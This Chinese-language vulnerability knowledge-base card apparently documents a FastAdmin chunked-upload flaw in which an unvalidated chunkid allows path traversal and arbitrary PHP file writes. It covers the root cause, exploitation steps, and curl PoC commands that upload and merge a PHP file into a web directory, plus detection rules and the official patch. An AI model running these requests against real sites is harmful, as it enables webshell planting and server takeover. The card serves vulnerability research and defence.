---
id: web-generic-file-upload-fastadmin-chunkid-traversal-webshell
title: FastAdmin 前台分片上传 chunkid 拼接注入：合并时用未过滤 chunkid 拼路径写任意 PHP 文件 getshell（<1.2.0.20210401_beta）
type: scenario
domain: web
path: web/generic/file-upload
technique: fastadmin-chunkid-merge-arbitrary-file-write
tags:
- php
- fastadmin
- thinkphp
- file-upload
- chunked-upload
- path-traversal
- rce
- webshell
cve: []
severity: high
confidence: high
status: verified
affected_versions: < V1.2.0.20210401_beta
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V926
  verified_at: '2026-11-17T21:15:16+08:00'
  notes: 已对照原文（xz 8894）全文与 9 张本地图（01-08、10，09缺失）核对：图01 upload.php chunking=true；图02 Common.php 的 chunkid/action 分发与 merge(chunkid,chunkcount,filename)；图03 Upload::chunk 的 RUNTIME_PATH.chunks 与 chunkid-index.part 拼接；图04 分片上传请求（application/octet-stream、chunkid=hhh.php）与 code:1 响应；图05 hhh.php-0.part 落盘；图06 merge 的 uploadPath=chunkDir/DS/chunkid、fopen 追加分片、new File(uploadPath) 与 filename 保存名、isTest(true)；图08 浏览器访问 runtime/chunks/hhh.php 输出 phpinfo(7.2.33)（前部 JPEG 乱码与分片内容吻合），最终执行已证实；图10 修复补丁 preg_match('/^[a-z0-9-]{36}$/')。原文『漏洞危害范围：< V1.2.0.20210401_beta』明确，affected_versions 已正确。已修正卡片利用步骤第3步：merge 报 Chunk file info error 由分片缺失/chunkcount 不符触发，filename 仅作保存名不影响落盘路径（原文图07即合并后的重复请求）。dedup 其余（YiFangCMS 分片合并、.NET chunked 等）均 related 非同链。未验证点：原文未演示 ../ 穿越实例（该断言来自原文『任意文件』描述与 UUID 正则修复推理），外链利用脚本未访问。
url: /docs/web/generic/file-upload/web-generic-file-upload-fastadmin-chunkid-traversal-webshell/
draft: false
kb_aliases:
- FastAdmin 前台文件上传
- FastAdmin 分片上传 RCE
- FastAdmin chunkid 路径穿越
- FastAdmin Upload::chunk
- chunkid 任意文件写入
---

## 一句话结论

FastAdmin 前台 `ajax/upload` 的分片上传在 `Upload::chunk()` 用未过滤的 `chunkid` 拼分片文件名、在 `Upload::merge()` 又用同一个 `chunkid` 拼合并后的落盘路径，两处都不校验扩展名与路径字符；有上传权限的账号把 `chunkid` 设为 `../` 穿越路径加 `.php` 后缀（或直接利用运行时 `chunks` 目录可访问），即可把 PHP 内容合并写成 webshell 执行；官方在 1.2.0.20210401_beta 中用 36 位 UUID 正则限制 `chunkid` 修复。

## 原理

- **入口与开关**：`application/api/controller/Common.php` 的 `upload` 方法在请求带 `chunkid` 时进入分片流程，并要求 `upload.chunking` 配置开启（默认关闭）。`action=merge` 调 `Upload::merge($chunkid, $chunkcount, $filename)`，否则调 `Upload::chunk($chunkid, $chunkindex, $chunkcount)`。
- **分片落地**：`Upload::chunk()` 要求分片 Content-Type 为 `application/octet-stream`，拼出 `$destDir = RUNTIME_PATH . 'chunks'`、`$fileName = $chunkid . '-' . $chunkindex . '.part'`，再 `move_uploaded_file` 落盘。`chunkid`、`chunkindex` 均来自 POST，未做路径字符过滤。
- **合并落盘**：`merge()` 用 `$filePath = $this->chunkDir . DS . $chunkid` 作为最终文件路径，逐个追加 `"{$filePath}-{$i}.part"` 分片内容，最后 `new File($uploadPath)` 并把 `$filename` 作为保存名。最终路径完全由 `chunkid` 决定，且合并流程不检查 `savekey`、`mimetype` 白名单（普通上传才有这些校验），也不限制扩展名。
- **穿越为何成立**：`chunkid` 同时用于“分片名前缀”和“合并目标路径”，攻击者传 `../../public/uploads/shell.php` 时，分片写到 `runtime/chunks/../../public/uploads/shell.php-0.part`，合并又把同名前缀的分片内容写进 `public/uploads/shell.php`——两处路径一致，因此穿越后仍能正确找到分片。
- **直接利用运行时目录**：即便不做目录穿越，若 `runtime/chunks` 位于 Web 可访问范围（文章环境即如此），`chunkid=hhh.php` 合并后直接请求 `runtime/chunks/hhh.php` 也执行 PHP。
- **修复逻辑**：官方补丁在 `merge()` 开头加 `preg_match('/^[a-z0-9-]{36}$/', $chunkid)`，把 `chunkid` 限定为 UUID，slash、点号与扩展名被一并排除；关闭分片功能同样可消除入口。

## 触发条件

- FastAdmin < V1.2.0.20210401_beta。
- `application/extra/upload.php` 中 `chunking` 为 true（默认关闭，需站点开启）。
- 攻击者持有具有前台上传权限的账号（前台会员/接口上传权限）。
- 分片接口可访问（`/index/ajax/upload`），且目标路径可写、Web 容器对落地目录按 PHP 解析（或可穿越到 Web 目录）。

## 利用步骤

1. 登录取得上传权限会话，确认分片功能开启（向 `ajax/upload` 带 `chunkid` 探测，未开启返回 Chunk file disabled）。
2. 上传分片：POST 到 `/index/ajax/upload`，multipart 中文件部分 `Content-Type: application/octet-stream`，附件内容为 PHP 代码；表单字段 `chunkid=../../public/uploads/shell.php`、`chunkindex=0`、`chunkcount=1`。
3. 触发合并：再 POST 一次，`action=merge`、`chunkid` 与上一步一致、`chunkcount` 须等于已上传的分片数（缺分片会先 clean 再报 Chunk file info error，原文图 07 即因分片已被合并/清理而失败）；`filename` 仅作 File 对象的保存名，不影响落盘路径。
4. 访问落地文件：如 `http://target/public/uploads/shell.php`，或在 runtime 可访问时访问 `http://target/runtime/chunks/<chunkid>`；用 `<?php phpinfo(); ?>` 验证解析后再换 webshell/命令执行载荷。
5. 清理：合并成功后消息会 unlink 分片，失败时用 `action=clean` 与相同 `chunkid` 清理分片残留。

## PoC

```bash
# 1) 上传唯一分片（内容为 PHP）
curl -s -b 'PHPSESSID=<session>' -X POST 'http://target/index/ajax/upload' \
  -F 'file=@shell.jpg;type=application/octet-stream' \
  -F 'chunkid=../../public/uploads/shell.php' \
  -F 'chunkindex=0' -F 'chunkcount=1'

# 2) 合并分片（filename 为保存名，路径由 chunkid 决定）
curl -s -b 'PHPSESSID=<session>' -X POST 'http://target/index/ajax/upload' \
  --data 'action=merge&chunkid=../../public/uploads/shell.php&chunkindex=0&chunkcount=1&filename=shell.php'

# 3) 访问
curl -s 'http://target/public/uploads/shell.php'
```

`shell.jpg` 内容：`<?php phpinfo(); ?>`。

## 变体与关联

- [[web-generic-file-upload-yifangcms-webuploader-chunk-merge-rce]]：另一 CMS 的分片合并任意文件写入，参数名不同（uploadPath/md5value/name），同类“合并阶段不校验扩展名”问题。
- [[web-generic-file-upload-dotnet-chunked-pathkey-filename-aspx-webshell]]：.NET 分片接口 pathkey/filename 可控的 aspx 落盘，思路一致。
- [[web-php-rce-fastadmin-auth-rule-condition-code-injection-webshell]]：同产品的后台权限规则代码注入链，可组合用于后台场景。
- [[web-php-file-inclusion-fastadmin-lang-traversal-database-admin-takeover]]：同产品未授权 lang 穿越读配置，可用于无账号时先拿后台/数据库凭据。
- 变体：`chunkid` 不带穿越但 `runtime/chunks` 可访问时直接写 PHP；分片数量大于 1 时每个 `chunkindex` 都要上传对应分片；Windows 下可用 `..\..\public\shell.php`。

## 检测与防御

- 检测：访问日志中 `chunkid` 含 `../`、反斜杠、点号或非 36 位 UUID；`runtime/chunks` 出现 `.php` 结尾的分片/合并文件；上传接口返回成功后 Web 目录新增 PHP 文件。
- 防御：升级到 V1.2.0.20210401_beta 及以上；不需要分片就关闭 `chunking`；对 `chunkid` 强制 UUID 正则（官方补丁）；合并前校验最终路径必须位于 chunks 目录内（realpath 前缀判断），并只允许安全保存名；上传目录禁止 PHP 解析、`runtime` 移出 Web 根目录。
- 响应：清理 chunks 目录与异常 PHP 文件，排查上传账号是否被盗用，轮换会话与凭据。
